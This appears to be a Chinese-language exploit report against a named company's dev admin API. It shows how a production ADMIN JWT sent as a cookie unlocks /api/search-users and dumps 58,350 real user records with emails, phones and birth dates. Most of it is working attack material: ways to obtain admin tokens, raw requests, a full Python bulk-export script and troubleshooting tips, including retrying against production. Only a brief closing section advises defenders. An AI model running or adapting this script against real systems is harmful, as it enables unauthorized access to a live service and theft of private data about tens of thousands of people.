# getsetup dev nimda 跨环境信任生产 ADMIN JWT → /api/search-users 全量用户导出

## 1. 结论
- 入口：`https://nimda.www.gsudevelopment.com/api/search-users`（dev 管理端后端）
- 信任模型：只校验 JWT 签名，不校验签发环境 / audience / 认证头形态
- 认证载体：**仅** Cookie `auth._token.local=<裸JWT>`
- 后果：生产签发的 `scope=["ADMIN"]` JWT 在 dev 管理端完全生效，可翻页导出 58,350 条真实用户记录（email 全量，phone 部分），字段共约 20 个（id / first_name / last_name / email / phone / country / zip_code / date_of_birth / source / scope / ...）

## 2. 前置条件
1. 一个生产 getsetup 的 `scope=["ADMIN"]` JWT（来源可以是 OTP 接管、SSO 会话复用、dev 共享签名密钥自签等）。
2. 请求必须用 Cookie 形态：`Cookie: auth._token.local=<ADMIN_JWT>`。
   - `Authorization: Bearer <同 token>` → 401，不要混用。
3. HTTPS 可达 `nimda.www.gsudevelopment.com`；证书异常时 verify=False。

## 3. 手工复现（三步定标）

### 3.1 正例：Cookie 形态 + 生产 ADMIN JWT
```http
GET /api/search-users?limit=10&offset=0 HTTP/1.1
Host: nimda.www.gsudevelopment.com
Accept: application/json
Cookie: auth._token.local=<ADMIN_JWT>
```
```json
HTTP/1.1 200 OK
{
  "paginationInfo": {"totalCount": 58350, "currentPageCount": 10, "currentPage": 1, "totalPages": 5835, "hasNextPage": true},
  "users": [
    {"id": "<id>", "first_name": "ma***", "last_name": "de***",
     "email": "ma***@gmail.com", "phone": null, "country": "US",
     "zip_code": "06901", "date_of_birth": "1965-01-01T00:00:00.000Z",
     "source": "DIRECT", "scope": "MEMBER"}
  ]
}
```

### 3.2 反例一：零凭据
```
GET /api/search-users?limit=10&offset=0
→ 401 {"message":"UNAUTHORIZED_ACCESS"}
```

### 3.3 反例二：Bearer 形态
```
GET /api/search-users?limit=10&offset=0
Authorization: Bearer <ADMIN_JWT>
→ 401 {"type":"a","code":401,"message":"Unauthenticated"}
```

### 3.4 阴性对照（证明 200 只在 dev nimda 出现）
```
同 Cookie 打 https://webapi.gsudevelopment.com/api/search-users
  → 401 33B {"message":"UNAUTHORIZED_ACCESS"}
同 Cookie 打 https://nimda.www.getsetup.io/api/search-users
  → 500 993B "cmsAPIClient.searchUsers: RequestError: certificate has expired"
    （鉴权已通过，被上游 CMS API TLS 证书过期拦住）
匿名打 https://nimda.www.getsetup.io/api/search-users
  → 401 33B
```

## 4. 分页与导出
- 服务端把 `limit` 钳制到 **100 条/页**：`limit=1000` 与 `limit=5000` 都只返回 100 条（响应约 49885B）。
- `offset` 不受限，可线性递增翻完全部 `totalCount`（本例 58,350 → 584 页）。
- 首屏 100 条中：email 100 条，phone 14 条（大量记录 phone 为空）。

### 4.1 导出脚本
```python
#!/usr/bin/env python3
# usage: python export_search_users.py --jwt <ADMIN_JWT> --out users.jsonl
import argparse, json, sys, time
import urllib3, requests

urllib3.disable_warnings()

ap = argparse.ArgumentParser()
ap.add_argument("--jwt", required=True)
ap.add_argument("--base", default="https://nimda.www.gsudevelopment.com")
ap.add_argument("--out", default="users.jsonl")
ap.add_argument("--start-offset", type=int, default=0)
ap.add_argument("--sleep", type=float, default=0.5)
args = ap.parse_args()

s = requests.Session()
s.trust_env = False                       # 绕过系统代理/TUN
s.verify = False
s.headers.update({
    "Accept": "application/json",
    "Cookie": f"auth._token.local={args.jwt}",
})

seen, total, offset, page = set(), None, args.start_offset, 0
with open(args.out, "a", encoding="utf-8") as f:
    while True:
        url = f"{args.base}/api/search-users"
        r = s.get(url, params={"limit": 100, "offset": offset}, timeout=30)
        if r.status_code != 200:
            print(f"[!] offset={offset} HTTP {r.status_code}: {r.text[:200]}", file=sys.stderr)
            sys.exit(2)
        j = r.json()
        total = j.get("paginationInfo", {}).get("totalCount", total)
        users = j.get("users") or []
        if not users:
            break
        for u in users:
            uid = u.get("id")
            if uid in seen:
                continue
            seen.add(uid)
            f.write(json.dumps(u, ensure_ascii=False) + "\n")
        f.flush()
        page += 1
        print(f"[+] page {page} offset={offset} got={len(users)} total={total} unique={len(seen)}")
        if total is not None and offset + len(users) >= total:
            break
        if len(users) < 100:              # 服务端钳制 100，短页即末页
            break
        offset += len(users)
        time.sleep(args.sleep)

print(f"[done] {len(seen)} records -> {args.out}")
```

## 5. 判据小结
| 条件 | 期望 | 含义 |
|---|---|---|
| dev nimda + `Cookie: auth._token.local=<prod ADMIN JWT>` | 200 + totalCount>0 + 真实 email | 跨环境信任成立 |
| dev nimda 零凭据 | 401 UNAUTHORIZED_ACCESS | 端点非公开 |
| dev nimda + `Authorization: Bearer` 同 token | 401 Unauthenticated | 只信 Cookie 形态 |
| dev webapi 同 Cookie | 401 UNAUTHORIZED_ACCESS | 信任仅限 nimda |
| prod nimda 同 Cookie | 500 cert expired | 鉴权通过，上游故障 ≠ 无权限 |

## 6. 失败排查
- **401 Unauthenticated**：token 放进了 Authorization 头、Cookie 名不是 `auth._token.local`、JWT 过期、scope 不含 `ADMIN`。
- **401 UNAUTHORIZED_ACCESS (33B)**：打到了 `webapi.gsudevelopment.com` 或生产 nimda 的匿名路径，不是目标信任面。
- **500 `cmsAPIClient.searchUsers ... certificate has expired`**：生产侧鉴权已过，上游 CMS API TLS 证书过期；不是权限不足，可等待/换时间点。
- **200 但 users 空**：offset 越界，或自定义 orderBy 打乱分页；用默认 `orderBy=update_date&orderByDirection=desc` 重试。

## 7. 处置建议（给防守方）
- 管理端 JWT 必须校验 `iss` / `aud` / 环境标识，dev 与 prod 使用不同签名密钥。
- 统一认证头语义，避免 Cookie / Bearer 双形态产生信任分叉。
- `/api/search-users` 的 offset 分页应加导出配额与审计告警（单会话 584 页属异常）。